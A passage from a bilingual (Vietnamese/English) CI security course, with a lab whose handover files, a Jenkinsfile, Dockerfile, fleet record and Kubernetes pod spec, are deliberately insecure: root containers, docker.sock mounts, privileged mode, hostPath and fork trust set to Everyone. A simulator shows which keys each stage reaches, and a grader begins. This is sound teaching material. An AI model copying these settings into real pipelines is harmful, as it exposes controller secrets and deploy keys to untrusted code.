<div class="kv"><span class="k">Ephemeral agent (agent dùng một lần)</span><span class="v">Tạo cho một build, xong thì xoá.</span></div>
<div class="kv"><span class="k">Persistence (bám lại)</span><span class="v">Mã độc để lại thứ gì đó chạy tiếp ở build sau.</span></div>
<div class="kv"><span class="k">Egress (chiều mạng ra)</span><span class="v">Kết nối do máy của mình mở ra ngoài.</span></div>
<div class="kv"><span class="k">Allowlist (danh sách cho phép)</span><span class="v">Chỉ đích có tên mới đi được, còn lại bị chặn.</span></div>
<div class="kv"><span class="k">Protected runner (runner được bảo vệ)</span><span class="v">Runner GitLab chỉ nhận job của nhánh, tag được bảo vệ.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
<li>Build là chạy mã; máy build phải được coi như có thể bị mã đó chiếm.</li>
<li>Controller giữ mọi bí mật: 0 executor là bước đầu, còn phải giữ quyền quản trị, thư viện trusted và bản vá.</li>
<li>Trust chỉ chọn Jenkinsfile, label chỉ chọn máy; không cái nào là quyền hạn.</li>
<li>Agent dùng một lần cắt đường bám lại; <code>agent { docker }</code> chưa phải là nó.</li>
<li>Biến proxy không chặn được mã độc; chặn chiều ra phải làm ở tầng mạng, và phải thử mới tin.</li>
</ul>

<h3>Nguồn và đọc thêm</h3>
<a class="link-card" href="https://www.jenkins.io/doc/book/security/controller-isolation/" target="_blank" rel="noopener">
  <span class="lc-ico">🏰</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Controller Isolation</span><span class="lc-sub">Quyền của built-in node, 0 executor, Agent → Controller Access Control.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/security/build-authorization/" target="_blank" rel="noopener">
  <span class="lc-ico">🪪</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Access Control for Builds</span><span class="lc-sub">Build chạy dưới danh nghĩa nào và vì sao đáng lo.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/using/using-credentials/" target="_blank" rel="noopener">
  <span class="lc-ico">🔑</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Using credentials</span><span class="lc-sub">Scope System và Global.</span></span>
</a>
<a class="link-card" href="https://github.com/jenkinsci/github-branch-source-plugin/blob/master/src/main/resources/org/jenkinsci/plugins/github_branch_source/ForkPullRequestDiscoveryTrait/help-trust.html" target="_blank" rel="noopener">
  <span class="lc-ico">🍴</span>
  <span class="lc-body"><span class="lc-title">GitHub Branch Source — fork trust help</span><span class="lc-sub">Nghĩa chính xác của bốn mức tin cậy.</span></span>
</a>
<a class="link-card" href="https://plugins.jenkins.io/docker-plugin/" target="_blank" rel="noopener">
  <span class="lc-ico">🐳</span>
  <span class="lc-body"><span class="lc-title">Docker plugin (Jenkins)</span><span class="lc-sub">Một container làm agent, một build, rồi gỡ.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/runner/security/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">GitLab Runner — Security</span><span class="lc-sub">Rủi ro của executor, phân đoạn mạng, runner dùng lại.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/pipelines/merge_request_pipelines/" target="_blank" rel="noopener">
  <span class="lc-ico">🔀</span>
  <span class="lc-body"><span class="lc-title">GitLab — Merge request pipelines</span><span class="lc-sub">MR từ fork và việc chạy pipeline trong project cha.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/runners/configure_runners/" target="_blank" rel="noopener">
  <span class="lc-ico">🔒</span>
  <span class="lc-body"><span class="lc-title">GitLab — Configure runners</span><span class="lc-sub">Runner được bảo vệ.</span></span>
</a>
<a class="link-card" href="https://docs.docker.com/reference/compose-file/networks/" target="_blank" rel="noopener">
  <span class="lc-ico">🌐</span>
  <span class="lc-body"><span class="lc-title">Compose file — networks</span><span class="lc-sub">Thuộc tính internal.</span></span>
</a>
<a class="link-card" href="https://kubernetes.io/docs/concepts/services-networking/network-policies/" target="_blank" rel="noopener">
  <span class="lc-ico">🚧</span>
  <span class="lc-body"><span class="lc-title">Kubernetes — Network Policies</span><span class="lc-sub">Chiều ra mặc định và yêu cầu về plugin mạng.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/variables/" target="_blank" rel="noopener">
  <span class="lc-ico">🗝️</span>
  <span class="lc-body"><span class="lc-title">GitLab — CI/CD variables</span><span class="lc-sub">Biến Protected và pipeline nào được dùng.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/environments/protected_environments/" target="_blank" rel="noopener">
  <span class="lc-ico">🚦</span>
  <span class="lc-body"><span class="lc-title">GitLab — Protected environments</span><span class="lc-sub">Ai được deploy, và gói nào có.</span></span>
</a>
<a class="link-card" href="https://docs.github.com/en/actions/reference/workflows-and-actions/events-that-trigger-workflows" target="_blank" rel="noopener">
  <span class="lc-ico">🔔</span>
  <span class="lc-body"><span class="lc-title">GitHub Docs — Events that trigger workflows</span><span class="lc-sub">pull_request từ fork so với pull_request_target.</span></span>
</a>
<a class="link-card" href="https://docs.github.com/en/actions/reference/security/secure-use" target="_blank" rel="noopener">
  <span class="lc-ico">📄</span>
  <span class="lc-body"><span class="lc-title">GitHub Docs — Secure use reference</span><span class="lc-sub">Runner tự host, just-in-time và phần cứng dùng lại.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/security/advisory/2024-01-24/" target="_blank" rel="noopener">
  <span class="lc-ico">⚠️</span>
  <span class="lc-body"><span class="lc-title">Jenkins Security Advisory 2024-01-24</span><span class="lc-sub">Thông báo chính thức về CVE-2024-23897.</span></span>
</a>
<a class="link-card" href="https://blog.pypi.org/posts/2024-12-11-ultralytics-attack-analysis/" target="_blank" rel="noopener">
  <span class="lc-ico">📦</span>
  <span class="lc-body"><span class="lc-title">PyPI — Ultralytics attack analysis</span><span class="lc-sub">Bài phân tích chính thức vụ tấn công chuỗi cung ứng 2024.</span></span>
</a>
</div>
`,
    },
    {
      title: "3.4 — 🧪 Lab 3: put every build on the right agent|||3.4 — 🧪 Lab 3: xếp mỗi build vào đúng agent",
      slug: "jgc-3-4-lab",
      type: "EXERCISE",
      isFreePreview: true,
      description: "Rà một đội máy build LabFlow để mã người lạ lên được controller, sửa Jenkinsfile, Dockerfile CI, hồ sơ máy và pod template, chấm 10 điểm, rồi làm Mốc dự án 3.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 3 · Lesson 3.4 · Lab and Project milestone 3</span>
<h2>A green agent fleet can still run a stranger's code on the controller: put every build on the right machine</h2>
<p class="lead">This lab turns all of chapter 3 into one real task: take over a LabFlow build setup someone else left behind, see for yourself which machine each stage lands on and which keys it can reach, fix it, then grade it with a program. You finish with a Docker agent you can use for your own topic, and you can explain why each kind of build lives in its own place.</p>
<p>Before you start: the lab from <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">lesson 0.1</a> (folder <code>jgc-lab</code> with <code>labflow/</code>), Node 22.18 or newer, Git, curl, shellcheck (a shell script linter). The local part needs neither Docker nor Jenkins. The real-Jenkins part needs the separate Docker daemon for the agent set up in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-1-docker-agent">lesson 3.1</a>. On Windows, work inside WSL (Linux running inside Windows).</p>
<div class="callout ok"><p>↪ Already covered in <a href="/courses/github-actions/learn?lessonSlug=ga-13-3-bao-mat-self-hosted">GitHub Actions 13.3 — self-hosted runner security</a> and <a href="/courses/github-actions/learn?lessonSlug=ga-13-4-mo-rong">13.4 — scaling runners</a>: a PR (pull request) runs the very code inside it, a long-lived machine keeps things from earlier jobs, and build machines can be created on demand and thrown away. This lab does not teach those again. It works with what is specific to Jenkins in chapter 3: <code>agent</code>, labels, executors, <code>args</code>, pod templates and the Trust setting.</p></div>

<h3>The situation: "the build is green, why touch it"</h3>
<p>A made-up scenario. In your first week as an intern, your mentor says: "The client is about to let an outside partner send PRs to the LabFlow repo. Review the build machines for me first." You receive four files. The author moved to another project and left one sentence: "It all runs in Docker, very clean."</p>
<p>Think like someone taking over the keys of a workshop. "Every door has a lock" is not enough. You take each bunch of keys and try it: which rooms can the hired outsider open? Here the "keys" are labels and Docker rights, the "rooms" are the machines, and the "valuables" are the deploy key (used to put a new version on a server) and the controller's data (the controller is the machine that coordinates Jenkins).</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">Build the handover folder</span><span class="lz-d">A script copies the LabFlow code and tries it in a "clean room".</span></div><div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">Draw the machine map</span><span class="lz-d">A program shows where each stage lands and which keys it reaches.</span></div><div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">Fix four files and grade</span><span class="lz-d">A 10-point grader runs on your machine.</span></div><div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">Move to a real Jenkins</span><span class="lz-d">Run the Dockerfile agent on its own branch.</span></div></div>

<h3>Chapter 3 map: three questions for reviewing a fleet</h3>
<div class="lz-map"><div class="lz-node"><span class="lz-badge">3.1</span><div class="lz-nbody"><div class="lz-ntitle">What does the build run in, and what survives?</div><div class="lz-nsub"><a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-1-docker-agent">agent { docker } and dockerfile</a>: pinned images, the <code>args</code> flags, cache volumes, uid rights, <code>docker.sock</code>.</div></div></div><div class="lz-node"><span class="lz-badge">3.2</span><div class="lz-nbody"><div class="lz-ntitle">If the machine is a pod, what does the order form say?</div><div class="lz-nsub"><a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-2-k8s-agent">Pod templates</a>: containers, resources, user, token.</div></div></div><div class="lz-node"><span class="lz-badge">3.3</span><div class="lz-nbody"><div class="lz-ntitle">Whose code may reach which machine?</div><div class="lz-nsub"><a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-3-bao-mat-agent">Agent security</a>: 0 executors on the controller, Trust, single-use machines, outbound network.</div></div></div></div>
<p>Four words repeat throughout. An <strong>agent</strong> is a worker machine Jenkins sends commands to. An <strong>executor</strong> is one "seat" on a machine, each seat running one job. A <strong>label</strong> is how you pick a machine. A <strong>volume</strong> is storage managed by Docker that stays after the container is removed.</p>

<h3>The task and its requirements</h3>
<p>Fix four files in <code>ban-giao/</code> (the handover folder): <code>Jenkinsfile</code>, <code>ci-agent/Dockerfile</code>, <code>doi-agent.yaml</code> and <code>ci/pod.yaml</code>. Do <strong>not</strong> change <code>src/</code>, <code>test/</code> or the scripts in <code>ci/</code> to get a pass. Do not delete <code>deploy_key</code> from the fleet: it has to live somewhere or nothing can be deployed.</p>
<ol>
<li>A stranger's PR from a fork (their own copy of the repo) cannot pick a machine, reaches no key and never runs on the controller.</li>
<li><code>built-in</code> (the controller machine acting as a build place) has 0 executors.</li>
<li>Branch <code>main</code> runs to the end without hanging. Only the deploy stage, on a machine labelled <code>deploy</code>, may see the key. A PR does not deploy.</li>
<li>Every image used for building is pinned to a version.</li>
<li><code>args</code> has no <code>docker.sock</code> (the door for commanding Docker), no <code>--privileged</code> (elevated mode), no root, no host network.</li>
<li>Unmerged code runs on a single-use machine and shares no cache volume with the <code>main</code> build.</li>
<li>The smoke test (calls a few core paths) runs in an image built from <code>ci-agent/Dockerfile</code> that has <code>curl</code>; the folder <code>/npm-cache</code> belongs to uid (numeric user id) 1000. The grader accepts two ways of having <code>curl</code>: installing it with <code>apt-get install</code> (several lines joined with <code>&#92;</code> are fine), or using a full node image such as <code>node:22-bookworm</code> that already ships it. Folder ownership must be set with <code>chown</code>, for example <code>chown 1000:1000 /npm-cache</code> or <code>chown -R node:node /npm-cache</code> (<code>node</code> is the name of uid 1000 in the node image).</li>
<li><code>ci/pod.yaml</code>, used when running on Kubernetes: token mounting off, not root, no privileged or hostPath (mounting the cluster machine's disk directly), pinned image.</li>
<li>In that pod, every container declared in the file (<code>jnlp</code> included) has a CPU request, a memory request (request: reserved amount) and a memory limit (ceiling). The tool container can stay waiting, and it does not override the command of the <code>jnlp</code> container (the one running the agent software).</li>
</ol>

<h3>Starting code: build the handover folder</h3>
<p>Create <code>jgc-lab/b34</code> (next to <code>jgc-lab/labflow</code>), then run <code>npm install js-yaml@4</code> inside it (a YAML reading library). All files below live in <code>b34</code>. The first is <code>doc-jf.mjs</code> from lesson 2.1, which reads a Jenkinsfile into a tree by its braces:</p>
<pre><code class="language-javascript">// Reads a Jenkinsfile into a tree by { }. Does NOT understand Groovy: enough for the declarative skeleton only.
const MANH = /'''[&#92;s&#92;S]*?'''|'(?:&#92;&#92;.|[^'&#92;&#92;&#92;n])*'|"(?:&#92;&#92;.|[^"&#92;&#92;&#92;n])*"|&#92;/&#92;/[^&#92;n]*|&#92;/&#92;*[&#92;s&#92;S]*?&#92;*&#92;/|[&#92;s&#92;S]/g;

export function docCay(chu) {
  const goc = { head: '', dong: 0, con: [], chamPhay: [] };
  const chong = [goc];
  let dem = '', dongDau = 1, dong = 1, ngoac = 0;
  const chot = () =&gt; {
    if (dem.trim()) chong.at(-1).con.push({ head: dem.trim(), dong: dongDau, con: null });
    dem = '';
  };
  for (const [m] of chu.matchAll(MANH)) {
    if (m.startsWith('//') || m.startsWith('/*')) { /* skip comments */ }
    else if (m === '{') {
      const nut = { head: dem.trim(), dong: dem.trim() ? dongDau : dong, con: [] };
      chong.at(-1).con.push(nut);
      chong.push(nut);
      dem = '';
    } else if (m === '}') { chot(); chong.pop(); }
    else if (m === '&#92;n' &amp;&amp; ngoac === 0) chot();
    else {
      if (m === ';' &amp;&amp; ngoac === 0) goc.chamPhay.push(dong);
      if (m === '(') ngoac++;
      if (m === ')') ngoac--;
      if (!dem.trim()) dongDau = dong;
      dem += m;
    }
    dong += m.split('&#92;n').length - 1;
  }
  chot();
  if (chong.length !== 1) throw new Error('thiếu hoặc thừa dấu { }');
  return goc;
}

export const ten = (nut) =&gt; nut.head.split(/[&#92;s(]/)[0];
export const tim = (nut, t) =&gt; nut?.con?.find((c) =&gt; ten(c) === t);
export const tenStage = (nut) =&gt; nut.head.match(/&#92;(&#92;s*['"](.*)['"]&#92;s*&#92;)/)?.[1];</code></pre>
<p><code>00-dung.sh</code> copies the LabFlow code into <code>ban-giao/</code>, writes two more scripts, then runs test and smoke in a "clean room": an empty HOME folder and no environment variable inherited from your machine except <code>PATH</code> (the list of folders searched for commands). The goal is to prove one thing before talking security: <strong>LabFlow's test step needs no secret at all</strong>.</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Usage: ./00-dung.sh [labflow-dir]. Creates ban-giao/ from the LabFlow code, then tries it in a "clean room".
set -euo pipefail
cd "$(dirname "$0")"
nguon="$(cd "&#36;{1:-../labflow}" &amp;&amp; pwd)"
rm -rf ban-giao
mkdir -p ban-giao/ci ban-giao/ci-agent
cp -R "$nguon/package.json" "$nguon/src" "$nguon/test" ban-giao/
cp "$nguon/ci/test.sh" "$nguon/ci/smoke.sh" ban-giao/ci/

cat &gt; ban-giao/ci/dong-goi.sh &lt;&lt;'HET'
#!/usr/bin/env bash
set -euo pipefail
cd "$(dirname "$0")/.."
rm -rf dist
mkdir -p dist
tar -czf "dist/labflow-&#36;{BUILD_NUMBER:-local}.tgz" package.json src
echo "da dong goi"
HET

cat &gt; ban-giao/ci/deploy-gia.sh &lt;&lt;'HET'
#!/usr/bin/env bash
# FAKE deploy: only prints what it would do.
set -euo pipefail
echo "DEPLOY GIA labflow -&gt; &#36;{DICH:?chua dat DICH}"
HET

chmod +x ban-giao/ci/*.sh
(cd ban-giao &amp;&amp; npm install --package-lock-only --offline --no-audit --no-fund &gt; /dev/null)

# Clean room: empty HOME, no environment variable inherited from your machine except PATH
sach="$(mktemp -d)"
trap 'rm -rf "$sach"' EXIT
mkdir "$sach/home"
cp -R ban-giao "$sach/ws"
# shellcheck disable=SC2016
env -i PATH="$PATH" HOME="$sach/home" PORT=20433 bash -c '
  set -euo pipefail
  cd "$1"
  npm ci --offline --no-audit --no-fund &gt; /dev/null
  ./ci/test.sh
  ./ci/smoke.sh
' _ "$sach/ws"
echo "--- build de lai gi trong HOME vua rong:"
ls -A "$sach/home"</code></pre>
<p>Run <code>chmod +x 00-dung.sh &amp;&amp; ./00-dung.sh</code> (it uses port 20433 on <code>127.0.0.1</code>). Output on the authoring machine (macOS arm64, Node 26.8.1):</p>
<div class="out">== test LabFlow @ local ==
..
== xong ==
curl: (7) Failed to connect to 127.0.0.1 port 20433 after 0 ms: Couldn't connect to server
200 /health
200 /api/phong
200 /api/trung?phong=A1&amp;tu=8&amp;den=10
SMOKE OK
--- build de lai gi trong HOME vua rong:
.npm</div>
<p>The <code>curl: (7)</code> line is the first call, before the server was listening; <code>curl</code> retried and passed. You may not see that line. The last two lines matter: HOME started empty and after one build it already holds <code>.npm</code>. Every build leaves traces.</p>
<p>Now save the four files "the previous person left" into <code>ban-giao/</code>. <strong>Running <code>00-dung.sh</code> again deletes all of <code>ban-giao/</code></strong>, so copy half-finished work elsewhere first. First file, <code>ban-giao/Jenkinsfile</code>:</p>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  options {
    timeout(time: 15, unit: 'MINUTES')
    disableConcurrentBuilds()
  }
  environment {
    npm_config_cache = '/npm-cache'
  }
  stages {
    stage('Test') {
      agent {
        docker {
          image 'node'
          args '-u root -v /var/run/docker.sock:/var/run/docker.sock -v labflow-npm:/npm-cache'
        }
      }
      steps {
        sh 'npm ci'
        sh './ci/test.sh'
      }
    }
    stage('Smoke') {
      agent {
        docker {
          image 'node:22-bookworm'
        }
      }
      steps {
        sh './ci/smoke.sh'
      }
    }
    stage('Dong goi') {
      steps {
        sh './ci/dong-goi.sh'
      }
    }
    stage('Deploy staging') {
      when {
        branch 'main'
      }
      environment {
        DICH = 'staging'
      }
      steps {
        sh './ci/deploy-gia.sh'
      }
    }
  }
}</code></pre>
<p><code>ban-giao/ci-agent/Dockerfile</code> (written by the previous person, then used by nobody):</p>
<pre><code class="language-text">FROM node:latest
RUN npm install -g npm</code></pre>
<p><code>ban-giao/doi-agent.yaml</code>. This is a "fleet record" in a format invented for this lab, <strong>not</strong> a Jenkins configuration file. <code>trust</code> is the trust level for fork PRs, <code>ephemeral</code> means single-use machine, <code>secrets</code> lists the valuables on that machine. The previous person installed Docker straight on the controller "for convenience":</p>
<pre><code class="language-yaml"># Fleet record of this lab. A format INVENTED for this lesson, NOT JCasC.
trust: Everyone
nodes:
  - name: agent1
    executors: 1
    labels: [linux]
    docker: true
    ephemeral: false
    secrets: [deploy_key]
  - name: built-in
    executors: 2
    labels: [built-in]
    docker: true
    ephemeral: false
    secrets: [master.key, credentials.xml]</code></pre>
<p><code>ban-giao/ci/pod.yaml</code>:</p>
<pre><code class="language-yaml">apiVersion: v1
kind: Pod
spec:
  containers:
    - name: node
      image: node
      command: ["sleep"]
      args: ["99d"]
      securityContext:
        privileged: true
      volumeMounts:
        - { name: sock, mountPath: /var/run/docker.sock }
  volumes:
    - name: sock
      hostPath: { path: /var/run/docker.sock }</code></pre>
<p>(These four files are not run on a real Jenkins, Docker or cluster in this lesson — the authoring machine does not use those tools. Their behaviour is simulated in the next section.) Before running anything, read from top to bottom and write down every spot you suspect.</p>

<h3>See it yourself: the "which stage lands where" map</h3>
<p><code>01-ban-do.mjs</code> reads <em>your own</em> Jenkinsfile and fleet record, then hands out executors to each stage in order. Its output is in Vietnamese: "khoá với tới" means "keys within reach", "CÓ CỬA RA MÁY" means "has a way out to the host", "TREO" means "hangs".</p>
<table><thead><tr><th>Rules it keeps</th><th>What it ignores</th></tr></thead><tbody>
<tr><td>A top-level pipeline agent holds one executor throughout; a stage with its own agent (without <code>reuseNode</code>, that is, not reusing that seat) asks for one more</td><td>Queues of many builds, the "Docker label" setting, how real Jenkins chooses between several free machines (here: the first one in the file)</td></tr>
<tr><td>A label picks a machine with a free executor; <code>when</code> with <code>branch</code>, <code>changeRequest</code>, <code>not</code></td><td>Groovy, plugins, code checkout, <code>stash</code></td></tr>
<tr><td>Running directly on the machine, or in a container with <code>docker.sock</code> or privileged, counts as reaching that machine's keys</td><td>Container vulnerabilities, environment variables, network paths. A container without those two flags is treated as not seeing the host's files</td></tr>
<tr><td>Only the <code>Everyone</code> level lets a stranger's PR use its own Jenkinsfile</td><td>The middle Trust levels are considered only for a "stranger"</td></tr>
</tbody></table>
<pre><code class="language-javascript">// Map of "which stage lands on which machine and what it can reach there". Reads your Jenkinsfile and doi-agent.yaml.
// Usage: node 01-ban-do.mjs ban-giao
import fs from 'node:fs';
import path from 'node:path';
import { pathToFileURL } from 'node:url';
import yaml from 'js-yaml';
import { docCay, ten, tim, tenStage } from './doc-jf.mjs';

const chu = (cau) =&gt; cau?.match(/'([^']*)'/)?.[1];

function docAgent(nut) {
  if (!nut || nut.head === 'agent none') return null;
  if (nut.head === 'agent any') return { loai: 'may', args: '' };
  const trong = tim(nut, 'docker') ?? tim(nut, 'dockerfile');
  const noi = trong ?? nut;
  const lay = (k) =&gt; chu(tim(noi, k)?.head);
  return {
    loai: trong ? ten(trong) : 'may',
    label: lay('label'), image: lay('image'), dir: lay('dir'), args: lay('args') ?? '',
    dungLai: tim(noi, 'reuseNode')?.head.endsWith('true') ?? false,
  };
}

// when: only understands branch, changeRequest, not
function dung(nut, nhanh) {
  const t = ten(nut);
  if (t === 'when') return nut.con.filter((c) =&gt; ten(c) !== 'beforeAgent').every((c) =&gt; dung(c, nhanh));
  if (t === 'not') return !nut.con.every((c) =&gt; dung(c, nhanh));
  if (t === 'branch') return nhanh === chu(nut.head);
  if (t === 'changeRequest') return nhanh.startsWith('PR-');
  throw new Error(&#96;mô phỏng không hiểu điều kiện: &#36;{t}&#96;);
}

export function docThuMuc(thuMuc) {
  const doc = (f) =&gt; fs.readFileSync(path.join(thuMuc, f), 'utf8');
  return { thuMuc, doc, p: tim(docCay(doc('Jenkinsfile')), 'pipeline'), doi: yaml.load(doc('doi-agent.yaml')) };
}

export function chay({ p, doi }, nhanh) {
  const ban = {}; // executors currently held on each node
  const xin = (label) =&gt; {
    const n = doi.nodes.find((x) =&gt; x.executors &gt; (ban[x.name] ?? 0) &amp;&amp; (!label || x.labels.includes(label)));
    if (n) ban[n.name] = (ban[n.name] ?? 0) + 1;
    return n;
  };
  const kq = { stages: [], hong: null };
  const goc = docAgent(tim(p, 'agent'));
  const nodeGoc = goc &amp;&amp; xin(goc.label);
  if (goc &amp;&amp; !nodeGoc) return { ...kq, hong: 'TREO: không node nào nhận được pipeline' };
  for (const s of tim(p, 'stages').con) {
    const khiNao = tim(s, 'when');
    if (khiNao &amp;&amp; !dung(khiNao, nhanh)) continue;
    const rieng = docAgent(tim(s, 'agent'));
    const a = rieng ?? goc;
    const xinThem = rieng &amp;&amp; !rieng.dungLai;
    const node = xinThem ? xin(rieng.label) : nodeGoc;
    if (!node) { kq.hong = &#96;TREO ở stage "&#36;{tenStage(s)}": không còn executor trống phù hợp&#96;; break; }
    const hop = a.loai !== 'may';
    if (hop &amp;&amp; !node.docker) { kq.hong = &#96;ĐỎ ở stage "&#36;{tenStage(s)}": &#36;{node.name} không có Docker&#96;; break; }
    const moCua = /docker&#92;.sock|--privileged/.test(a.args);
    kq.stages.push({
      ten: tenStage(s), node, a, moCua,
      lenh: tim(s, 'steps').con.map((c) =&gt; c.head).join('&#92;n'),
      voiToi: !hop || moCua ? node.secrets : [],
      volume: [...a.args.matchAll(/-v ([a-z][&#92;w.-]*):/g)].map((m) =&gt; m[1]),
    });
    if (xinThem) ban[node.name] -= 1; // give the executor back when the stage ends
  }
  return kq;
}

export const duocDungJenkinsfileRieng = (trust) =&gt; trust === 'Everyone';

function in1(ct, tieuDe, nhanh) {
  console.log(&#96;&#92;n== &#36;{tieuDe}&#96;);
  const kq = chay(ct, nhanh);
  for (const s of kq.stages) {
    const o = s.a.loai === 'may' ? 'thẳng trên máy' : &#96;trong container&#36;{s.moCua ? ' CÓ CỬA RA MÁY' : ''}&#96;;
    console.log(&#96;   &#36;{s.ten} -&gt; &#36;{s.node.name} (&#36;{o})&#96;);
    console.log(&#96;      khoá với tới: &#36;{s.voiToi.join(', ') || 'không'}&#36;{s.volume.length ? &#96; | volume: &#36;{s.volume.join(', ')}&#96; : ''}&#96;);
  }
  if (kq.hong) console.log(&#96;   &#36;{kq.hong}&#96;);
}

const tuChon = (ct) =&gt; ct.doi.nodes.filter((n) =&gt; n.executors &gt; 0)
  .map((n) =&gt; &#96;&#36;{n.name}[&#36;{n.secrets.join(', ') || 'không khoá'}]&#96;).join(' ');

if (import.meta.url === pathToFileURL(process.argv[1]).href) {
  console.log('MÔ PHỎNG (không phải Jenkins thật) — luật executor/label theo jenkins.io/doc/book/pipeline/syntax/');
  const ct = docThuMuc(process.argv[2] ?? 'ban-giao');
  in1(ct, 'push main', 'main');
  in1(ct, 'PR-7 của người lạ, không sửa Jenkinsfile', 'PR-7');
  console.log('&#92;n== PR của người lạ có sửa Jenkinsfile');
  console.log(duocDungJenkinsfileRieng(ct.doi.trust)
    ? &#96;   tự chọn được máy: &#36;{tuChon(ct)}&#96;
    : '   bản sửa bị bỏ qua: dùng Jenkinsfile của nhánh đích (script trong ci/ vẫn là của PR)');
  console.log('&#92;n== người đẩy được nhánh vào repo (hoặc tài khoản đó bị chiếm) sửa Jenkinsfile');
  console.log(&#96;   tự chọn được máy: &#36;{tuChon(ct)}&#96;);
}</code></pre>
<p>Run <code>node 01-ban-do.mjs ban-giao</code>:</p>
<div class="out">MÔ PHỎNG (không phải Jenkins thật) — luật executor/label theo jenkins.io/doc/book/pipeline/syntax/

== push main
   Test -&gt; built-in (trong container CÓ CỬA RA MÁY)
      khoá với tới: master.key, credentials.xml | volume: labflow-npm
   Smoke -&gt; built-in (trong container)
      khoá với tới: không
   Dong goi -&gt; agent1 (thẳng trên máy)
      khoá với tới: deploy_key
   Deploy staging -&gt; agent1 (thẳng trên máy)
      khoá với tới: deploy_key

== PR-7 của người lạ, không sửa Jenkinsfile
   Test -&gt; built-in (trong container CÓ CỬA RA MÁY)
      khoá với tới: master.key, credentials.xml | volume: labflow-npm
   Smoke -&gt; built-in (trong container)
      khoá với tới: không
   Dong goi -&gt; agent1 (thẳng trên máy)
      khoá với tới: deploy_key

== PR của người lạ có sửa Jenkinsfile
   tự chọn được máy: agent1[deploy_key] built-in[master.key, credentials.xml]

== người đẩy được nhánh vào repo (hoặc tài khoản đó bị chiếm) sửa Jenkinsfile
   tự chọn được máy: agent1[deploy_key] built-in[master.key, credentials.xml]</div>
<p>Read it slowly, point by point.</p>
<ul>
<li><strong>Test runs on the controller.</strong> The pipeline holds the only seat of <code>agent1</code>. The Test stage asks for another, and the machine with free seats is <code>built-in</code>. There it runs as root with <code>docker.sock</code>, so it reaches <code>master.key</code> and <code>credentials.xml</code>.</li>
<li><strong>A stranger's PR takes exactly that path.</strong> <code>when</code> skips the Deploy stage, but the <code>Dong goi</code> (packaging) stage still runs <em>the PR's own</em> <code>ci/dong-goi.sh</code> on the machine that holds <code>deploy_key</code>. No deploy is needed to steal the deploy key.</li>
<li><strong>One volume for everyone.</strong> Both the PR and <code>main</code> write into <code>labflow-npm</code>.</li>
<li><strong>The stranger picks the machine.</strong> <code>trust: Everyone</code> lets the PR use its own Jenkinsfile.</li>
</ul>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">1</span><span class="lz-t">A stranger opens a PR</span><span class="lz-d">Edits one test file only, not the Jenkinsfile.</span></div><div class="lz-step"><span class="lz-k">2</span><span class="lz-t">The pipeline holds agent1</span><span class="lz-d">That machine's only seat is gone.</span></div><div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Test lands on the controller</span><span class="lz-d">A root container holding docker.sock.</span></div><div class="lz-step"><span class="lz-k">4</span><span class="lz-t">Keys become readable</span><span class="lz-d">Code in a test commands the machine's Docker.</span></div></div>
<div class="pitfall co-tieu-de"><p><strong>Trap — "it all runs in Docker, so it is clean".</strong> A container only gives a fresh toolset. It does not decide <em>which machine</em> is chosen, and <code>docker.sock</code> in <code>args</code> opens a way out of the container. How to avoid it: for every stage answer three questions: which machine, which flags, what is worth taking there.</p></div>

<h3>Rubric: the 10-point grader</h3>
<p>The rubric (table of grading criteria) here is a program, so you cannot go easy on yourself.</p>
<table><thead><tr><th>#</th><th>Criterion</th><th>Points</th><th>How the grader checks</th><th>Review in</th></tr></thead><tbody>
<tr><td>1</td><td>Stranger's PR picks no machine, sees no key, stays off the controller</td><td>2</td><td>Simulates PR-7</td><td>3.3</td></tr>
<tr><td>2</td><td><code>built-in</code> has 0 executors</td><td>1</td><td>Reads <code>doi-agent.yaml</code></td><td>3.3</td></tr>
<tr><td>3</td><td><code>main</code> finishes, the key is visible to the deploy stage only</td><td>1</td><td>Simulates <code>main</code> and PR-7</td><td>3.1, 3.3</td></tr>
<tr><td>4</td><td>Images pinned</td><td>1</td><td><code>image</code> or the <code>FROM</code> line</td><td>3.1</td></tr>
<tr><td>5</td><td>Clean <code>args</code></td><td>1</td><td>Text search</td><td>3.1</td></tr>
<tr><td>6</td><td>Single-use machine, separate volumes</td><td>1</td><td>Compares the two simulated runs</td><td>3.1, 3.3</td></tr>
<tr><td>7</td><td>CI image has the tool and the rights</td><td>1</td><td>Reads the Dockerfile in use, with <code>&#92;</code> lines joined</td><td>3.1</td></tr>
<tr><td>8</td><td>Safe pod</td><td>1</td><td>Reads <code>ci/pod.yaml</code></td><td>3.2</td></tr>
<tr><td>9</td><td>Every container has CPU and memory requests and a memory limit; containers keep their roles</td><td>1</td><td>Reads <code>ci/pod.yaml</code></td><td>3.2</td></tr>
</tbody></table>
<p>Save as <code>b34/02-cham.mjs</code>:</p>
<pre><code class="language-javascript">// Grades lab 3 out of 10. Usage: node 02-cham.mjs ban-giao
import yaml from 'js-yaml';
